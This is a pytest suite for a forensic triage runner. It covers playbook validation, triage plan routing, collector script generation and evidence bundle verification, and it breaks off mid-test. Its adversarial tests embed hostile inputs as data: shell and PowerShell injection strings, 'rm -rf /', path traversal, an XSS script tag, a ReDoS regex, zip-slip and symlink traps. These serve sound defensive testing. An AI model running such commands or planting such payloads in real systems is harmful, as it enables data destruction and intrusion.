# SPDX-License-Identifier: Apache-2.0
# Copyright 2025-2026 Quashawn Ashley

"""4-pillar unit and adversarial gate tests for the CISA BOD 26-04 Forensic Triage Runner."""

from __future__ import annotations

import hashlib
import io
import json
import os
from pathlib import Path
import stat
import subprocess
import tarfile
import time
from typing import Any, Dict, List, Optional
import zipfile

import pytest

from vulnparse_pin.storage.db import VppDatabase
from vulnparse_pin.storage.repositories import (
    get_triage_run,
    save_triage_run,
    update_triage_run_evidence,
)
from vulnparse_pin.triage import (
    TRIAGE_EVIDENCE_SCHEMA_VERSION,
    TRIAGE_PLAN_SCHEMA_VERSION,
    VERDICT_CLEAN,
    VERDICT_INCONCLUSIVE,
    VERDICT_SUSPICIOUS,
    build_triage_plan,
    is_triage_evidence_manifest_dict,
    load_builtin_playbooks,
    load_playbooks_from_dir,
    pack_triage_evidence,
    verify_triage_evidence_bundle,
    write_triage_plan_kit,
)
from vulnparse_pin.triage import packager as triage_packager
from vulnparse_pin.triage import router as triage_router
from vulnparse_pin.triage.analyzer import MAX_HITS_PER_RULE, analyze_target_artifacts
from vulnparse_pin.triage.packager import _build_deterministic_targz_bytes
from vulnparse_pin.triage.playbook_loader import validate_playbook
from vulnparse_pin.triage.script_compiler import (
    compile_linux_posix_collector,
    compile_windows_powershell_collector,
    validate_collection_workspace,
    validate_resource_limits,
)
from vulnparse_pin.utils.schema_validate import (
    validate_triage_evidence_manifest_schema,
    validate_triage_playbook_schema,
)


def _sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _create_test_db(
    tmp_path: Path,
    *,
    run_id: str = "run_test_01",
    assets: Optional[List[Dict[str, Any]]] = None,
    findings: Optional[List[Dict[str, Any]]] = None,
) -> VppDatabase:
    db = VppDatabase(tmp_path / f"{run_id}.duckdb")
    conn = db.conn
    conn.execute(
        "INSERT INTO runs (run_id, created_at_utc, vpp_version, profile) VALUES (?, ?, ?, ?)",
        [run_id, "2026-06-01T00:00:00Z", "2.2.0", "bod-26-04"],
    )
    for a in assets or []:
        conn.execute(
            """
            INSERT INTO assets (
                run_id, asset_id, canonical_key, hostname, ip_address, os,
                declared_criticality, internet_facing, inventory_status
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                a["asset_id"],
                a.get("canonical_key", a["asset_id"]),
                a.get("hostname", a["asset_id"]),
                a.get("ip_address", "198.51.100.10"),
                a.get("os", "Ubuntu 24.04 Linux"),
                a.get("criticality", "critical"),
                bool(a.get("internet_facing", True)),
                "matched",
            ],
        )

    for f in findings or []:
        cve = f.get("primary_cve")
        cves_list = f.get("cves") or ([cve] if cve else [])
        conn.execute(
            """
            INSERT INTO findings (
                run_id, finding_id, asset_id, scoring_track, primary_cve,
                cves_json, cwes_json, title, description, affected_port,
                protocol, service_name, location_uri, scanner_severity,
                detection_mode, signal_reliability, source_format
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                f["finding_id"],
                f["asset_id"],
                "cve_threat",
                cve,
                json.dumps(cves_list),
                json.dumps(f.get("cwes", [])),
                f.get("title", "Vulnerability Finding"),
                f.get("description", ""),
                f.get("port", 443),
                "tcp",
                f.get("service_name", "https"),
                f.get("location_uri", ""),
                "Critical",
                "credentialed_host",
                1.0,
                "nessus",
            ],
        )
        for c in cves_list:
            conn.execute(
                "INSERT OR IGNORE INTO finding_cves (run_id, finding_id, cve_id) VALUES (?, ?, ?)",
                [run_id, f["finding_id"], c],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO enrichment_snapshots (
                    run_id, cve_id, cvss_score, epss_score, in_kev, verified_exploit
                ) VALUES (?, ?, ?, ?, ?, ?)
                """,
                [run_id, c, 9.8, 0.95, bool(f.get("in_kev", True)), True],
            )
        conn.execute(
            """
            INSERT INTO aci_signals (
                run_id, finding_id, asset_id, capabilities_json, chains_json,
                matched_tokens_json, confidence, uplift_score
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                f["finding_id"],
                f["asset_id"],
                json.dumps(f.get("aci_capabilities", [])),
                "[]",
                "[]",
                0.9,
                1.0,
            ],
        )
        assumed = {
            "ssvc_path": (
                f"public={bool(f.get('internet_facing', True))}|exp=active|"
                f"auto={bool(f.get('automatable', True))}|impact={f.get('technical_impact', 'total')}"
            ),
            "ssvc_inputs": {
                "publicly_exposed": bool(f.get("internet_facing", True)),
                "exploitation": "active",
                "automatable": bool(f.get("automatable", True)),
                "technical_impact": f.get("technical_impact", "total"),
            },
            "decision_status": f.get("decision_status", "active"),
        }
        conn.execute(
            """
            INSERT INTO triage_decisions (
                run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                rationale_summary
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                f["finding_id"],
                f["asset_id"],
                "bod-26-04",
                f.get("priority_tier", "P1"),
                "OAL-1",
                "Act",
                f.get("sla_bucket", "3-day + Forensic Triage"),
                3,
                f.get("decision_status", "active"),
                json.dumps(assumed),
                f.get("rationale_summary", "BOD 26-04 3-day forensic triage"),
            ],
        )
    return db


def _make_clean_linux_root(root_dir: Path, *, large_log_mb: int = 0) -> None:
    (root_dir / "proc" / "1").mkdir(parents=True, exist_ok=True)
    (root_dir / "proc" / "200").mkdir(parents=True, exist_ok=True)
    (root_dir / "proc" / "net").mkdir(parents=True, exist_ok=True)
    (root_dir / "proc" / "self").mkdir(parents=True, exist_ok=True)
    (root_dir / "var" / "log" / "nginx").mkdir(parents=True, exist_ok=True)
    (root_dir / "etc").mkdir(parents=True, exist_ok=True)

    (root_dir / "proc" / "1" / "comm").write_text("systemd\n", encoding="utf-8")
    (root_dir / "proc" / "1" / "status").write_text("PPid:\t0\n", encoding="utf-8")
    (root_dir / "proc" / "1" / "cmdline").write_bytes(b"/sbin/init\x00")
    (root_dir / "proc" / "1" / "cgroup").write_text("0::/init.scope\n", encoding="utf-8")

    (root_dir / "proc" / "200" / "comm").write_text("nginx\n", encoding="utf-8")
    (root_dir / "proc" / "200" / "status").write_text("PPid:\t1\n", encoding="utf-8")
    (root_dir / "proc" / "200" / "cmdline").write_bytes(b"nginx: worker process\x00")

    (root_dir / "proc" / "net" / "tcp").write_text("sl local_address rem_address st\n", encoding="utf-8")
    (root_dir / "proc" / "self" / "mountinfo").write_text(
        "1 1 0:1 / / rw - ext4 /dev/sda1 rw\n", encoding="utf-8"
    )
    (root_dir / "etc" / "crontab").write_text("# clean cron\n", encoding="utf-8")
    (root_dir / "etc" / "os-release").write_text('NAME="Ubuntu"\n', encoding="utf-8")
    if large_log_mb > 0:
        line = "Jun  1 01:00:00 host sshd[1]: Accepted publickey for ops from 10.0.0.1 port 12345 ssh2\n"
        repeats = ((large_log_mb * 1024 * 1024) // len(line)) + 100
        (root_dir / "var" / "log" / "auth.log").write_text(line * repeats, encoding="utf-8")
    else:
        (root_dir / "var" / "log" / "auth.log").write_text(
            "Jun  1 01:00:00 host sshd[1]: Accepted publickey for ops from 10.0.0.1 port 12345 ssh2\n",
            encoding="utf-8",
        )


# ==============================================================================
# PILLAR 1: ERGONOMICS & INPUT VALIDATION
# ==============================================================================


def test_builtin_playbooks_load_all_seven_and_pass_jsonschema() -> None:
    playbooks = load_builtin_playbooks()
    expected_ids = {
        "windows_iis_web_rce",
        "linux_service_container_privesc",
        "appliance_fortinet_fortios",
        "appliance_paloalto_panos",
        "appliance_ivanti_connect_secure",
        "windows_os_baseline",
        "linux_os_baseline",
    }
    assert set(playbooks.keys()) == expected_ids
    for pid, pb in playbooks.items():
        validate_triage_playbook_schema(pb)
        assert pb["schema_version"] == "TriagePlaybook@1.0"
        assert pb["playbook_id"] == pid
        assert len(pb["step_2_preserve_and_collect"]) >= 3
        assert len(pb["step_5_triage_analysis"]) >= 3


@pytest.mark.parametrize(
    ("workspace", "platform"),
    [
        ("", "linux"),
        ("relative/path", "linux"),
        ("/", "linux"),
        ("/etc", "linux"),
        ("/etc/cron.d/vpp", "linux"),
        ("/usr/local/bin/vpp", "linux"),
        ("/root/.ssh/vpp", "linux"),
        ("/var/log/vpp", "linux"),
        ("/var/lib/vpp", "linux"),
        ("/run/vpp", "linux"),
        ("/tmp/../etc/triage", "linux"),
        ("/tmp/triage;id", "linux"),
        ("/tmp/triage$(whoami)", "linux"),
        ("/tmp/triage\x00bad", "linux"),
        ("C:\\", "windows"),
        ("C:\\Windows\\System32", "windows"),
        ("C:\\Program Files\\Triage", "windows"),
        ("C:\\Triage\\..\\Windows", "windows"),
        ("C:\\Triage;Remove-Item", "windows"),
        ("/var/tmp/posix_on_win", "windows"),
    ],
)
def test_ergonomics_invalid_collection_workspace_rejected(workspace: str, platform: str) -> None:
    with pytest.raises(ValueError):
        validate_collection_workspace(workspace, platform=platform)


def test_ergonomics_invalid_resource_limits_rejected() -> None:
    with pytest.raises(ValueError):
        validate_resource_limits(0, 64, 256)
    with pytest.raises(ValueError):
        validate_resource_limits(512, 512, 256)
    bad_bool: Any = True
    with pytest.raises(ValueError):
        validate_resource_limits(bad_bool, 64, 256)


def test_ergonomics_custom_playbook_validation_errors(tmp_path: Path) -> None:
    with pytest.raises(ValueError, match="does not exist"):
        load_playbooks_from_dir(tmp_path / "missing_dir")

    empty_dir = tmp_path / "empty_pb"
    empty_dir.mkdir()
    with pytest.raises(ValueError, match="No .yaml/.yml"):
        load_playbooks_from_dir(empty_dir)

    base = load_builtin_playbooks()["linux_os_baseline"]

    # Arbitrary shell command injection key rejected fail-closed
    bad_shell = json.loads(json.dumps(base))
    bad_shell["playbook_id"] = "custom_bad_shell"
    bad_shell["step_2_preserve_and_collect"][0]["shell_command"] = "rm -rf /"
    with pytest.raises(ValueError, match="forbidden arbitrary execution"):
        validate_playbook(bad_shell)

    # Nested-quantifier ReDoS regex rejected fail-closed
    bad_redos = json.loads(json.dumps(base))
    bad_redos["playbook_id"] = "custom_bad_redos"
    bad_redos["step_5_triage_analysis"][-1]["match"]["pattern"] = "(a+)+$"
    with pytest.raises(ValueError, match="nested quantifier"):
        validate_playbook(bad_redos)

    # Path-traversal output_filename rejected fail-closed
    bad_fname = json.loads(json.dumps(base))
    bad_fname["playbook_id"] = "custom_bad_fname"
    bad_fname["step_2_preserve_and_collect"][0]["source_spec"]["output_filename"] = "../etc/passwd"
    with pytest.raises(ValueError):
        validate_playbook(bad_fname)


# ==============================================================================
# PILLAR 2: OPERATIONAL EDGE CASES & LIVE POSIX /bin/sh EXECUTION
# ==============================================================================


def test_operational_empty_3day_run_produces_valid_plan_and_bundle(tmp_path: Path) -> None:
    db = _create_test_db(
        tmp_path,
        run_id="run_empty_3d",
        assets=[{"asset_id": "srv-01", "os": "Ubuntu 24.04"}],
        findings=[
            {
                "finding_id": "f-60d",
                "asset_id": "srv-01",
                "primary_cve": "CVE-2024-9999",
                "sla_bucket": "60-day",
            }
        ],
    )
    try:
        plan = build_triage_plan(db, run_id="run_empty_3d")
        plan_repeat = build_triage_plan(db, run_id="run_empty_3d")
    finally:
        db.close()

    assert plan["schema_version"] == TRIAGE_PLAN_SCHEMA_VERSION
    assert plan["status"] == "no_matching_findings"
    assert plan["targets"] == []
    assert plan["triage_id"] == plan_repeat["triage_id"]
    assert plan["plan_sha256"] == plan_repeat["plan_sha256"]

    kit = write_triage_plan_kit(plan, tmp_path / "kit")
    assert "triage_plan.json" in kit and "PLAYBOOK.md" in kit and "SHA256SUMS" in kit

    art_dir = tmp_path / "empty_arts"
    art_dir.mkdir()
    manifest = pack_triage_evidence(plan=plan, artifacts_source=art_dir, output_dir=tmp_path / "bundle")
    validate_triage_evidence_manifest_schema(manifest)
    # R5-AUD-01: Empty triage plan MUST NOT produce CLEAN_NO_IOC_DETECTED
    assert manifest["analysis"]["verdict"] == VERDICT_INCONCLUSIVE
    assert manifest["analysis"]["escalation_required"] is False
    assert "no_target_assets_in_triage_plan" in manifest["analysis"]["missing_required_artifacts"]
    ver = verify_triage_evidence_bundle(tmp_path / "bundle", fail_on="tamper")
    assert ver["verified"] is True
    ver_inc = verify_triage_evidence_bundle(tmp_path / "bundle", fail_on="inconclusive")
    assert ver_inc["verified"] is False and ver_inc["failure_reason"] == "inconclusive"


def test_operational_strict_4factor_include_14day_and_waivers(tmp_path: Path) -> None:
    db = _create_test_db(
        tmp_path,
        run_id="run_filters",
        assets=[
            {"asset_id": "a-strict", "os": "Ubuntu 24.04", "internet_facing": True},
            {"asset_id": "a-partial", "os": "Ubuntu 24.04", "internet_facing": True},
            {"asset_id": "a-14day", "os": "Windows Server 2022", "internet_facing": False},
            {"asset_id": "a-waived", "os": "Ubuntu 24.04", "internet_facing": True},
        ],
        findings=[
            {
                "finding_id": "f-strict",
                "asset_id": "a-strict",
                "primary_cve": "CVE-2024-21626",
                "sla_bucket": "3-day + Forensic Triage",
                "in_kev": True,
                "internet_facing": True,
                "automatable": True,
                "technical_impact": "total",
                "decision_status": "active",
            },
            {
                "finding_id": "f-partial",
                "asset_id": "a-partial",
                "primary_cve": "CVE-2024-6387",
                "sla_bucket": "3-day + Forensic Triage",
                "in_kev": True,
                "internet_facing": True,
                "automatable": False,
                "technical_impact": "partial",
                "decision_status": "active",
            },
            {
                "finding_id": "f-14day",
                "asset_id": "a-14day",
                "primary_cve": "CVE-2021-34473",
                "sla_bucket": "14-day",
                "in_kev": True,
                "internet_facing": False,
                "automatable": True,
                "technical_impact": "total",
                "decision_status": "active",
            },
            {
                "finding_id": "f-waived",
                "asset_id": "a-waived",
                "primary_cve": "CVE-2024-3094",
                "sla_bucket": "3-day + Forensic Triage",
                "in_kev": True,
                "internet_facing": True,
                "automatable": True,
                "technical_impact": "total",
                "decision_status": "deferred_valid",
            },
        ],
    )
    try:
        p_default = build_triage_plan(db, run_id="run_filters")
        assert [t["asset_id"] for t in p_default["targets"]] == ["a-partial", "a-strict"]

        p_strict = build_triage_plan(db, run_id="run_filters", strict_4factor=True)
        assert [t["asset_id"] for t in p_strict["targets"]] == ["a-strict"]

        p_14d = build_triage_plan(db, run_id="run_filters", include_14day=True)
        assert [t["asset_id"] for t in p_14d["targets"]] == ["a-14day", "a-partial", "a-strict"]

        p_waived_cve = build_triage_plan(db, run_id="run_filters", cves=["CVE-2024-3094"])
        assert [t["asset_id"] for t in p_waived_cve["targets"]] == ["a-waived"]

        p_waived_asset = build_triage_plan(db, run_id="run_filters", asset_ids=["a-waived"])
        assert [t["asset_id"] for t in p_waived_asset["targets"]] == ["a-waived"]
    finally:
        db.close()


def test_operational_live_posix_sh_execution_min_free_and_bundle_bounding(tmp_path: Path) -> None:
    pb = load_builtin_playbooks()["linux_service_container_privesc"]
    sh_text = compile_linux_posix_collector(
        triage_id="trg_v1_0123456789abcdef",
        safe_asset_slug="k8s-node-01",
        playbook=pb,
        min_free_mb=1,
        max_artifact_mb=1,
        max_bundle_mb=1,
    )
    sh_file = tmp_path / "collect_linux_k8s-node-01.sh"
    sh_file.write_text(sh_text, encoding="utf-8")
    os.chmod(sh_file, 0o700)

    syntax = subprocess.run(["/bin/sh", "-n", str(sh_file)], capture_output=True, text=True, check=False)
    assert syntax.returncode == 0, f"POSIX sh -n failed: {syntax.stderr}"

    fake_root = tmp_path / "fake_root_large"
    _make_clean_linux_root(fake_root, large_log_mb=2)
    ws_abort = tmp_path / "ws_abort"
    res_abort = subprocess.run(
        [
            "/bin/sh",
            str(sh_file),
            "--workspace-dir",
            str(ws_abort),
            "--min-free-mb",
            "999999999",
            "--root-prefix",
            str(fake_root),
        ],
        capture_output=True,
        text=True,
        check=False,
    )
    assert res_abort.returncode != 0
    assert not ws_abort.exists()

    ws_bounded = tmp_path / "ws_bounded"
    res_ok = subprocess.run(
        [
            "/bin/sh",
            str(sh_file),
            "--workspace-dir",
            str(ws_bounded),
            "--min-free-mb",
            "1",
            "--max-artifact-mb",
            "1",
            "--max-bundle-mb",
            "1",
            "--root-prefix",
            str(fake_root),
        ],
        capture_output=True,
        text=True,
        check=False,
    )
    assert res_ok.returncode == 0, f"Collector failed: {res_ok.stderr}"
    cm = json.loads((ws_bounded / "collection_manifest.json").read_text(encoding="utf-8"))
    assert cm["total_bytes_written"] <= 1048576
    assert any(a["truncated"] is True for a in cm["artifacts"])


def test_operational_hash_only_artifacts_inconclusive_targz_and_duckdb_repo(tmp_path: Path) -> None:
    db = _create_test_db(
        tmp_path,
        run_id="run_hash_only",
        assets=[{"asset_id": "lin-01", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-01", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_hash_only")
        saved_row = save_triage_run(db, run_id="run_hash_only", plan=plan)
        assert saved_row["triage_id"] == plan["triage_id"]

        partial_dir = tmp_path / "partial_arts"
        partial_dir.mkdir()
        (partial_dir / "linux_processes.json").write_text(
            '[{"pid":1,"ppid":0,"name":"systemd"}]', encoding="utf-8"
        )

        bundle_dir = tmp_path / "bundle_hash_only"
        archive_path = tmp_path / "evidence.tar.gz"
        manifest = pack_triage_evidence(
            plan=plan,
            artifacts_source=partial_dir,
            output_dir=bundle_dir,
            archive_path=archive_path,
            hash_only_artifacts=True,
            collected_before_patch=False,
        )
        validate_triage_evidence_manifest_schema(manifest)
        assert is_triage_evidence_manifest_dict(manifest)
        assert manifest["analysis"]["verdict"] == VERDICT_INCONCLUSIVE
        assert len(manifest["collection_provenance"]["hash_only_artifacts"]) == 1
        assert manifest["collection_provenance"]["collected_before_patch"] is False
        assert not (bundle_dir / "artifacts").exists()

        updated = update_triage_run_evidence(
            db,
            run_id="run_hash_only",
            triage_id=plan["triage_id"],
            manifest=manifest,
            status="PACKED",
            bundle_path=str(bundle_dir),
        )
        assert updated["verdict"] == VERDICT_INCONCLUSIVE
        fetched = get_triage_run(db, triage_id=plan["triage_id"], run_id="run_hash_only")
        assert fetched is not None and fetched["status"] == "PACKED"
    finally:
        db.close()

    v_tamper = verify_triage_evidence_bundle(archive_path, fail_on="tamper")
    assert v_tamper["verified"] is True
    v_inc = verify_triage_evidence_bundle(archive_path, fail_on="inconclusive")
    assert v_inc["verified"] is False
    assert v_inc["failure_reason"] == "inconclusive"

    sample_blobs = {"b.txt": b"beta", "dir/a.txt": b"alpha"}
    t1 = _build_deterministic_targz_bytes(sample_blobs)
    t2 = _build_deterministic_targz_bytes(sample_blobs)
    assert t1 == t2


# ==============================================================================
# PILLAR 3: CROSS-COMPONENT BOUNDARIES (3-TIER ROUTER, LIVE ML, APPLIANCES, DRILL)
# ==============================================================================


def test_cross_component_3tier_router_real_signed_ml_and_appliances(tmp_path: Path) -> None:
    """Exercise the real signed TriageArchetypeModel alongside Tier 1 & Tier 3 routing."""
    db = _create_test_db(
        tmp_path,
        run_id="run_router_live_ml",
        assets=[
            {"asset_id": "a-exact-iis", "os": "Windows Server 2022"},
            {"asset_id": "a-ml-iis-unseen", "os": "Windows Server 2022"},
            {"asset_id": "a-forti", "os": "FortiOS 7.4"},
            {"asset_id": "a-panos", "os": "PAN-OS 11.1"},
            {"asset_id": "a-ivanti", "os": "Ivanti Connect Secure 22.7"},
        ],
        findings=[
            {"finding_id": "f-1", "asset_id": "a-exact-iis", "primary_cve": "CVE-2021-34473"},
            {
                "finding_id": "f-2",
                "asset_id": "a-ml-iis-unseen",
                "primary_cve": "CVE-2099-1234",
                "title": "Unseen ASP.NET IIS w3wp remote deserialization web shell",
                "cwes": ["CWE-502"],
                "aci_capabilities": ["remote_execution", "deserialization"],
                "service_name": "iis",
                "port": 443,
            },
            {"finding_id": "f-4", "asset_id": "a-forti", "primary_cve": "CVE-2099-0001", "title": "FortiGate flaw"},
            {"finding_id": "f-5", "asset_id": "a-panos", "primary_cve": "CVE-2099-0002", "title": "GlobalProtect flaw"},
            {"finding_id": "f-6", "asset_id": "a-ivanti", "primary_cve": "CVE-2099-0003", "title": "Pulse Secure flaw"},
        ],
    )
    try:
        plan_active = build_triage_plan(db, run_id="run_router_live_ml", ml_mode="active")
        by_asset = {t["asset_id"]: t for t in plan_active["targets"]}

        assert by_asset["a-exact-iis"]["playbook_id"] == "windows_iis_web_rce"
        assert by_asset["a-exact-iis"]["routing_tier"] == "tier_1_exact_cve"

        ml_tgt = by_asset["a-ml-iis-unseen"]
        assert ml_tgt["playbook_id"] == "windows_iis_web_rce"
        assert ml_tgt["routing_trace"]["ml_prediction"] is not None
        assert ml_tgt["routing_trace"]["ml_prediction"]["model_id"] == "triage_archetype_v1_core"
        assert len(ml_tgt["routing_trace"]["ml_prediction"]["attributions"]) >= 1

        assert by_asset["a-forti"]["playbook_id"] == "appliance_fortinet_fortios"
        assert by_asset["a-forti"]["execution_mode"] == "appliance_manual"
        assert by_asset["a-panos"]["playbook_id"] == "appliance_paloalto_panos"
        assert by_asset["a-panos"]["execution_mode"] == "appliance_manual"
        assert by_asset["a-ivanti"]["playbook_id"] == "appliance_ivanti_connect_secure"
        assert by_asset["a-ivanti"]["execution_mode"] == "appliance_manual"
    finally:
        db.close()

    kit = write_triage_plan_kit(plan_active, tmp_path / "kit_router")
    assert not any("a-forti" in k and k.endswith((".sh", ".ps1")) for k in kit)
    assert not any("a-panos" in k and k.endswith((".sh", ".ps1")) for k in kit)
    assert not any("a-ivanti" in k and k.endswith((".sh", ".ps1")) for k in kit)
    assert "guides/PLAYBOOK_a-forti.md" in kit
    assert "guides/PLAYBOOK_a-panos.md" in kit
    assert "guides/PLAYBOOK_a-ivanti.md" in kit


def test_cross_component_router_ml_shadow_and_baseline_fallback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    db = _create_test_db(
        tmp_path,
        run_id="run_shadow",
        assets=[
            {"asset_id": "a-win-unseen", "os": "Windows Server 2022"},
            {"asset_id": "a-lin-unseen", "os": "Rocky Linux 9"},
        ],
        findings=[
            {
                "finding_id": "f-w",
                "asset_id": "a-win-unseen",
                "primary_cve": "CVE-2099-7777",
                "title": "Unseen custom daemon flaw",
            },
            {
                "finding_id": "f-l",
                "asset_id": "a-lin-unseen",
                "primary_cve": "CVE-2099-8888",
                "title": "Unseen generic kernel flaw",
            },
        ],
    )

    class _StubModel:
        def predict_archetype(self, **kwargs: Any) -> Dict[str, Any]:
            if "windows" in str(kwargs.get("os_hint", "")).lower():
                return {
                    "archetype": "windows_iis_web_rce",
                    "confidence": 0.91,
                    "probabilities": {"windows_iis_web_rce": 0.91, "windows_os_baseline": 0.09},
                    "attributions": [{"feature": "svc_web", "contribution": 1.2, "direction": "positive"}],
                    "model_id": "triage_archetype_v1_core",
                    "model_sha256": "a" * 64,
                }
            return {
                "archetype": "linux_service_container_privesc",
                "confidence": 0.41,
                "probabilities": {"linux_service_container_privesc": 0.41, "linux_os_baseline": 0.59},
                "attributions": [],
                "model_id": "triage_archetype_v1_core",
                "model_sha256": "a" * 64,
            }

    monkeypatch.setattr(triage_router, "_load_triage_archetype_model_hook", lambda: _StubModel())

    try:
        p_active = build_triage_plan(db, run_id="run_shadow", ml_mode="active")
        by_a = {t["asset_id"]: t for t in p_active["targets"]}
        assert by_a["a-win-unseen"]["playbook_id"] == "windows_iis_web_rce"
        assert by_a["a-win-unseen"]["routing_tier"] == "tier_2_ml"
        assert by_a["a-lin-unseen"]["playbook_id"] == "linux_os_baseline"
        assert by_a["a-lin-unseen"]["routing_tier"] == "tier_3_baseline"

        p_shadow = build_triage_plan(db, run_id="run_shadow", ml_mode="shadow")
        sh_w = {t["asset_id"]: t for t in p_shadow["targets"]}["a-win-unseen"]
        assert sh_w["playbook_id"] == "windows_os_baseline"
        assert sh_w["routing_tier"] == "tier_3_baseline"
        assert sh_w["routing_trace"]["ml_shadow_only"] is True
        assert sh_w["routing_trace"]["ml_prediction"]["archetype_id"] == "windows_iis_web_rce"
    finally:
        db.close()


def test_cross_component_is_triage_evidence_manifest_dict() -> None:
    assert is_triage_evidence_manifest_dict({"schema_version": TRIAGE_EVIDENCE_SCHEMA_VERSION}) is True
    assert is_triage_evidence_manifest_dict({"schema_version": "RemediationHandoff@1.0"}) is False
    assert is_triage_evidence_manifest_dict(None) is False
    assert is_triage_evidence_manifest_dict(["TriageEvidenceManifest@1.0"]) is False


# ==============================================================================
# PILLAR 4: ADVERSARIAL GATE TESTS
# ==============================================================================


def test_adversarial_zero_injection_firewall_in_ps1_sh_and_html(tmp_path: Path) -> None:
    hostile_tokens = [
        "$(id)",
        "`whoami`",
        "Remove-Item -Recurse",
        "INJECTED_PAYLOAD_MARKER",
        "<script>alert(1)</script>",
    ]
    hostile_title = (
        "\x1b[31mRCE $(id) `whoami` '; Remove-Item -Recurse -Force C:\\ # "
        "<script>alert(1)</script> INJECTED_PAYLOAD_MARKER\x00"
    )
    db = _create_test_db(
        tmp_path,
        run_id="run_inj",
        assets=[
            {"asset_id": "win;Remove-Item$(id)", "hostname": "h`whoami`", "os": "Windows Server 2022"},
            {"asset_id": "lin$(id)|sh", "hostname": "lin`whoami`", "os": "Ubuntu 24.04 Linux"},
        ],
        findings=[
            {
                "finding_id": "f-win-inj",
                "asset_id": "win;Remove-Item$(id)",
                "primary_cve": "CVE-2021-34473",
                "title": hostile_title,
                "description": hostile_title,
                "service_name": "iis$(id)`whoami`",
                "location_uri": "/autodiscover/$(id)",
            },
            {
                "finding_id": "f-lin-inj",
                "asset_id": "lin$(id)|sh",
                "primary_cve": "CVE-2024-21626",
                "title": hostile_title,
                "description": hostile_title,
                "service_name": "runc$(id)`whoami`",
                "location_uri": "/proc/$(id)",
            },
        ],
    )
    try:
        plan = build_triage_plan(db, run_id="run_inj")
    finally:
        db.close()

    kit = write_triage_plan_kit(plan, tmp_path / "inj_kit")
    ps1_paths = [Path(v) for k, v in kit.items() if k.endswith(".ps1")]
    sh_paths = [Path(v) for k, v in kit.items() if k.endswith(".sh")]
    assert len(ps1_paths) == 1 and len(sh_paths) == 1

    ps1_text = ps1_paths[0].read_text(encoding="utf-8")
    sh_text = sh_paths[0].read_text(encoding="utf-8")
    for tok in hostile_tokens:
        assert tok not in ps1_text, f"Hostile token {tok!r} leaked into .ps1 script!"
        assert tok not in sh_text, f"Hostile token {tok!r} leaked into .sh script!"
    assert "\x1b" not in ps1_text and "\x00" not in ps1_text
    assert "\x1b" not in sh_text and "\x00" not in sh_text

    chk = subprocess.run(["/bin/sh", "-n", str(sh_paths[0])], capture_output=True, text=True, check=False)
    assert chk.returncode == 0, f"sh -n failed: {chk.stderr}"

    arts = tmp_path / "inj_arts"
    win_tgt = next(t for t in plan["targets"] if t["target_platform"] == "windows")
    win_art_dir = arts / str(win_tgt["safe_asset_slug"])
    win_art_dir.mkdir(parents=True, exist_ok=True)
    (win_art_dir / "windows_iis_w3svc.log").write_text(
        "2026-06-01 /autodiscover/autodiscover.json <script>alert(1)</script>\n", encoding="utf-8"
    )
    pack_triage_evidence(plan=plan, artifacts_source=arts, output_dir=tmp_path / "inj_bundle")
    html_text = (tmp_path / "inj_bundle" / "TRIAGE_REPORT.html").read_text(encoding="utf-8")
    assert "Content-Security-Policy" in html_text
    assert "default-src 'none'" in html_text
    assert "<script>alert(1)</script>" not in html_text
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html_text


def test_adversarial_symlink_traps_rejected(tmp_path: Path) -> None:
    db = _create_test_db(
        tmp_path,
        run_id="run_sym",
        assets=[{"asset_id": "lin-sym", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-sym", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_sym")
    finally:
        db.close()

    outside_target = tmp_path / "outside.txt"
    outside_target.write_text("sensitive", encoding="utf-8")
    art_dir = tmp_path / "sym_arts"
    art_dir.mkdir()
    os.symlink(outside_target, art_dir / "linux_auth.log")
    with pytest.raises(ValueError, match="symlink"):
        pack_triage_evidence(plan=plan, artifacts_source=art_dir, output_dir=tmp_path / "out_sym")

    pb_dir = tmp_path / "sym_pb"
    pb_dir.mkdir()
    os.symlink(outside_target, pb_dir / "evil.yaml")
    with pytest.raises(ValueError, match="symlink"):
        load_playbooks_from_dir(pb_dir)

    pb = load_builtin_playbooks()["linux_os_baseline"]
    sh_path = tmp_path / "col.sh"
    sh_path.write_text(
        compile_linux_posix_collector(
            triage_id="trg_v1_0123456789abcdef", safe_asset_slug="lin", playbook=pb
        ),
        encoding="utf-8",
    )
    real_ws = tmp_path / "real_ws"
    real_ws.mkdir()
    link_ws = tmp_path / "link_ws"
    os.symlink(real_ws, link_ws)
    res = subprocess.run(
        ["/bin/sh", str(sh_path), "--workspace-dir", str(link_ws), "--min-free-mb", "1"],
        capture_output=True,
        text=True,
        check=False,
    )
    assert res.returncode != 0
    assert list(real_ws.iterdir()) == []


def test_adversarial_zip_slip_tar_slip_symlinks_and_decompression_bombs(tmp_path: Path) -> None:
    db = _create_test_db(
        tmp_path,
        run_id="run_arch",
        assets=[{"asset_id": "lin-a", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-a", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_arch")
    finally:
        db.close()

    zip_slip = tmp_path / "zip_slip.zip"
    with zipfile.ZipFile(zip_slip, "w") as zf:
        zf.writestr("../../evil.txt", "pwned")
    with pytest.raises(ValueError, match="traversal|escape"):
        pack_triage_evidence(plan=plan, artifacts_source=zip_slip, output_dir=tmp_path / "o1")

    zip_sym = tmp_path / "zip_sym.zip"
    with zipfile.ZipFile(zip_sym, "w") as zf:
        zi = zipfile.ZipInfo("linux_auth.log")
        zi.external_attr = (stat.S_IFLNK | 0o777) << 16
